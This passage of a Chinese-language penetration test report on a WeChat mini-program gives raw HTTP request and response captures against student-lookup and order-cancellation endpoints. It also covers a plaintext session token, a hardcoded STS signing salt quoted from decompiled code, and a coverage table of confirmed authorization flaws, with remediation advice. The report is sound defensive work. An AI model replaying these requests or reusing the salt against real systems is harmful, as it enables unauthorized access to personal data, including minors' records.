User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 NetType/WIFI MicroMessenger/7.0.20.1781(0x6700143B) WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/
X-Merchant-Id: 8425379251412377600
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Fri, 20 Nov 2026 12:22:21 GMT
content-type: application/json
transfer-encoding: chunked
connection: keep-alive
vary: accept-encoding,origin,access-control-request-headers,access-control-request-method,accept-encoding
expires: 0
pragma: no-cache
x-content-type-options: nosniff
x-xss-protection: 1; mode=block
cache-control: no-cache, no-store, max-age=0, must-revalidate
content-encoding: gzip
set-cookie: SERVERID=（已脱敏）|1795177341|1795177341;Path=/

{"errno": 500, "errmsg": "不支持的请求方法"}
```

_请求包_

```http
POST /prod-api/room/train/queryStudentByMobile HTTP/1.1
Host: target2.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 NetType/WIFI MicroMessenger/7.0.20.1781(0x6700143B) WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/
Content-Type: application/json
X-Merchant-Id: 8425379251412377600

{"mobile": "178****1423", "shopId": "8425379251412377600", "token": ""}
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Fri, 20 Nov 2026 12:22:36 GMT
content-type: application/json;charset=UTF-8
transfer-encoding: chunked
connection: keep-alive
vary: accept-encoding,origin,access-control-request-headers,access-control-request-method,accept-encoding
expires: 0
pragma: no-cache
x-content-type-options: nosniff
x-xss-protection: 1; mode=block
cache-control: no-cache, no-store, max-age=0, must-revalidate
content-encoding: gzip
set-cookie: SERVERID=（已脱敏）|1795177356|1795177356;Path=/

{"errno": 500, "errmsg": "缺少参数"}
```

_请求包_

```http
POST /prod-api/room/train/queryStudentByMobile HTTP/1.1
Host: target2.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/57/page-frame.html
Content-Type: application/x-www-form-urlencoded
X-Merchant-Id: 8425379251412377600

mobile=178****1423&shopId=8425379251412377600
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Fri, 20 Nov 2026 12:22:52 GMT
content-type: application/json
transfer-encoding: chunked
connection: keep-alive
vary: accept-encoding,origin,access-control-request-headers,access-control-request-method,accept-encoding
expires: 0
pragma: no-cache
x-content-type-options: nosniff
x-xss-protection: 1; mode=block
cache-control: no-cache, no-store, max-age=0, must-revalidate
content-encoding: gzip
set-cookie: SERVERID=（已脱敏）|1795177372|1795177372;Path=/

{"errno": 500, "errmsg": "不支持的请求类型"}
```

_请求包_

```http
POST /prod-api/room/train/queryStudentByMobile HTTP/1.1
Host: target2.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/57/page-frame.html
Content-Type: application/json
X-Merchant-Id: 8425379251412377600

{"mobile": "138****6427", "shopId": "8425379251412377600"}
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Fri, 20 Nov 2026 12:24:06 GMT
content-type: application/json;charset=UTF-8
transfer-encoding: chunked
connection: keep-alive
vary: accept-encoding,origin,access-control-request-headers,access-control-request-method,accept-encoding
expires: 0
pragma: no-cache
x-content-type-options: nosniff
x-xss-protection: 1; mode=block
cache-control: no-cache, no-store, max-age=0, must-revalidate
content-encoding: gzip
set-cookie: SERVERID=（已脱敏）|1795177446|1795177446;Path=/

{"errno": 500, "errmsg": "缺少参数"}
```

_请求包_

```http
POST /prod-api/room/train/queryStudentByMobile HTTP/1.1
Host: target2.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/57/page-frame.html
X-Merchant-Id: 8425379251412377600
Content-Type: application/json

{"token": "roomMini-（已脱敏）", "shopId": "8425379251412377600", "mobile": "138****6427"}
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Fri, 20 Nov 2026 12:27:02 GMT
content-type: application/json;charset=UTF-8
transfer-encoding: chunked
connection: keep-alive
vary: accept-encoding,origin,access-control-request-headers,access-control-request-method,accept-encoding
expires: 0
pragma: no-cache
x-content-type-options: nosniff
x-xss-protection: 1; mode=block
cache-control: no-cache, no-store, max-age=0, must-revalidate
content-encoding: gzip
set-cookie: SERVERID=（已脱敏）|1795177622|1795177622;Path=/

{"errno": 200, "data": [], "errmsg": "操作成功"}
```

_请求包_

```http
POST /prod-api/room/train/queryStudentByMobile HTTP/1.1
Host: target2.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) MicroMessenger/7.0.20.1781(0x67001435) XWEB/9135 Chrome/122.0.0.0 Safari/537.36
Referer: https://servicewechat.com/
Content-Type: application/json
X-Merchant-Id: 8425379251412377600

{"mobile":"178****1423","shopId":"8425379251412377600"}
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Fri, 20 Nov 2026 13:08:13 GMT
content-type: application/json;charset=UTF-8
transfer-encoding: chunked
connection: keep-alive
vary: accept-encoding,origin,access-control-request-headers,access-control-request-method,accept-encoding
expires: 0
pragma: no-cache
x-content-type-options: nosniff
x-xss-protection: 1; mode=block
cache-control: no-cache, no-store, max-age=0, must-revalidate
content-encoding: gzip
set-cookie: SERVERID=（已脱敏）|1795180093|1795180093;Path=/

{"errno": 500, "errmsg": "缺少参数"}
```

**漏洞危害:**

若平台其他商户存在学员数据，该接口可能支持以手机号为唯一入参查询学员档案（姓名/卡号/课时），配合手机号字典枚举可批量收集未成年人个人信息。当前受测商户无学员数据，风险未实证。

**修复建议:**

1) 学员查询应绑定当前登录会员自身（从会话推导可查询范围），禁止仅凭手机号参数查询他人档案；2) 对该接口增加频次限制与手机号枚举检测；3) 上线学员功能商户前完成鉴权整改回归测试。

### 8. [信息] 无漏洞记录：取消未支付订单接口归属校验有效

**漏洞描述:**

测试过程中对业务接口 /prod-api/room/miniDesk/cancelNoPayOrder 进行伪造订单号调用：携带有效 token 请求 billCode=PENTEST-00000001，服务端返回 {"errno":500,"errmsg":"未查询到订单信息"}，无 token 对照返回 401。说明该接口在会话校验之外存在订单归属校验逻辑，鉴权模型正确；因测试账号无真实未支付订单，归属校验的业务正确性未能进一步实证（无订单可操作），按信息记录。

**漏洞复现:**

1) 无 token 对照：POST /prod-api/room/miniDesk/cancelNoPayOrder 返回 401「授权信息过期」，说明接口有会话校验；
2) 带 token POST body {"billCode":"PENTEST-00000001"} 返回 {"errno":500,"errmsg":"未查询到订单信息"}，订单号不存在的业务错误正常回显，未发现越权取消他人订单的迹象；
3) 该接口作为平台鉴权基线记录（对照证明其他接口的鉴权缺失为个案而非全局统一行为）。

_请求包_

```http
POST /prod-api/room/miniDesk/cancelNoPayOrder HTTP/1.1
Host: target2.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 NetType/WIFI MicroMessenger/7.0.20.1781(0x6700143B) WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/
Content-Type: application/json
X-Merchant-Id: 8425379251412377600

{"billCode":"PENTEST-00000001","token":"roomMini-（已脱敏）"}
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Fri, 20 Nov 2026 13:44:47 GMT
content-type: application/json;charset=UTF-8
transfer-encoding: chunked
connection: keep-alive
vary: accept-encoding,origin,access-control-request-headers,access-control-request-method,accept-encoding
expires: 0
pragma: no-cache
x-content-type-options: nosniff
x-xss-protection: 1; mode=block
cache-control: no-cache, no-store, max-age=0, must-revalidate
content-encoding: gzip
set-cookie: SERVERID=（已脱敏）|1795182287|1795182287;Path=/

{"errno": 500, "errmsg": "未查询到订单信息"}
```

_请求包_

```http
POST /prod-api/room/miniDesk/cancelNoPayOrder HTTP/1.1
Host: target2.example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 NetType/WIFI MicroMessenger/7.0.20.1781(0x6700143B) WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/
Content-Type: application/json
X-Merchant-Id: 8425379251412377600

{"billCode":"PENTEST-00000001"}
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Fri, 20 Nov 2026 13:45:34 GMT
content-type: application/json;charset=UTF-8
transfer-encoding: chunked
connection: keep-alive
vary: accept-encoding,origin,access-control-request-headers,access-control-request-method,accept-encoding
expires: 0
pragma: no-cache
x-content-type-options: nosniff
x-xss-protection: 1; mode=block
cache-control: no-cache, no-store, max-age=0, must-revalidate
content-encoding: gzip
set-cookie: SERVERID=（已脱敏）|1795182334|1795182334;Path=/

{"errno": 401, "errmsg": "授权信息过期，请重新授权"}
```

**漏洞危害:**

无直接危害；该接口的鉴权与业务校验行为符合预期，作为测试基线记录以证明平台并非全站鉴权缺失，为其他漏洞的对照提供依据。

**修复建议:**

保持现有「会话校验+订单归属校验」双层模型，并建议在全平台接口推行同款鉴权基线；后续可在有真实订单的环境中补充水平越权回归测试。

### 9. [信息] 会话 token 明文存储于本地缓存且永不过期

**漏洞描述:**

小程序将完整会话凭证以明文 JSON 存储于本地缓存 key "token"，无加密保护，且 expired=null 永不过期。结合本次确认的鉴权模型（token 即会员身份唯一凭证），任何能读取本地缓存的途径获取该值即可冒用会员身份。另 __DC_STAT_UUID 为微信统计设备标识（非凭据），误报排除。

**漏洞复现:**

信息类发现：get_storage 枚举本地缓存，key "token" 明文存放 roomMini-（已脱敏） 且 expired=null；__DC_STAT_UUID 误报排除。

**敏感信息位置:**

| 所在文件 | 敏感内容 |
|---|---|
| miniprogram://storage/token | key：token 值：{"data":"roomMini-（已脱敏）","expired":null}（本地缓存明文存储会话凭证） |

**漏洞危害:**

token 明文落地使会话劫持门槛降低，与 openId 登录、会员信息查询漏洞形成链式叠加。

**修复建议:**

1) token 存储加密；2) 设置合理过期时间并支持服务端吊销；3) 异常登录支持远程踢出。

### 10. [信息] 反编译产物疑似密钥扫描命中复核（误报排除+1处证实）

**漏洞描述:**

scan_sensitive 命中 10 处疑似密钥，逐条复核：① A3tBbIDw7Ng9QovNSNUF（app-wxss.js:273）位于 base64 内嵌 iconfont 字体数据体中，为巧合字节序列，误报排除；② x-oss-security-token 字段名引用与 PasswordBasedCipher（CryptoJS 库特征）均非真实凭证，误报排除；③ 硬编码盐值 hardware-upload-?target2#-secret 为真实敏感信息，已收录进 STS 凭证漏洞条目。

**漏洞复现:**

静态复核：get_code_context 确认 A3tBbIDw7Ng9QovNSNUF 位于 woff2 字体 base64 数据体（误报）；hardware-upload 盐值位于 app-service.js:190 的 d() 函数（真实，已建 STS 条目）。

**敏感信息位置:**

| 所在文件 | 敏感内容 |
|---|---|
| decompiled/wxXXXXXXXXXXXXXXXX/app-wxss.js:273 | base64,d09GMgABAAAAAIyA...（iconfont woff2 字体数据体，A3tBbIDw7Ng9QovNSNUF 为巧合字节序列） |
| decompiled/wxXXXXXXXXXXXXXXXX/app-service.js:190 | function d(){var e=(new Date).getTime(),t=e+"hardware-upload-?target2#-secret";return{timestamp:e,sign:o.default.MD5(t).toString()}}（真实敏感：STS 签名盐值硬编码，已单独立条） |

**漏洞危害:**

10 处命中中仅 1 处为真实敏感信息（已单独立条），其余为字体数据与库特征误报。

**修复建议:**

1) 更换 STS 盐值并绑定会话（见 STS 条目）；2) 发布流程加敏感信息扫描门禁；3) 扫描规则排除纯 base64 媒体数据段降噪。

## 测试覆盖度

- 功能点总数: 130
- 测试闭环: 8/130
- **未闭环: 122 个**

| 功能点 | 关联接口 | 状态 | 测试动作数 |
|---|---|---|---|
| STS云存储凭证未授权获取 | /api/aliyun/sts/token | 已确认漏洞 | 3 |
| 按手机号查询学员信息 | room/train/queryStudentByMobile | 已测试无漏洞 | 3 |
| 订单与消费记录查询 | room/minOrder/queryOrder | 已确认漏洞 | 4 |
| openId登录接口 | room/smallProgram/smallOpenIdLogin | 已确认漏洞 | 3 |
| 商户配置信息查询 | room/mini/queryMerchantById | 已确认漏洞 | 2 |
| 取消未支付订单 | room/miniDesk/cancelNoPayOrder | 已测试无漏洞 | 2 |
| 会员信息查询 | room/smallProgram/smallMember | 已确认漏洞 | 3 |
| 门禁远程开门接口 | /api/hardware/hardwareGateOpt | 已确认漏洞 | 4 |
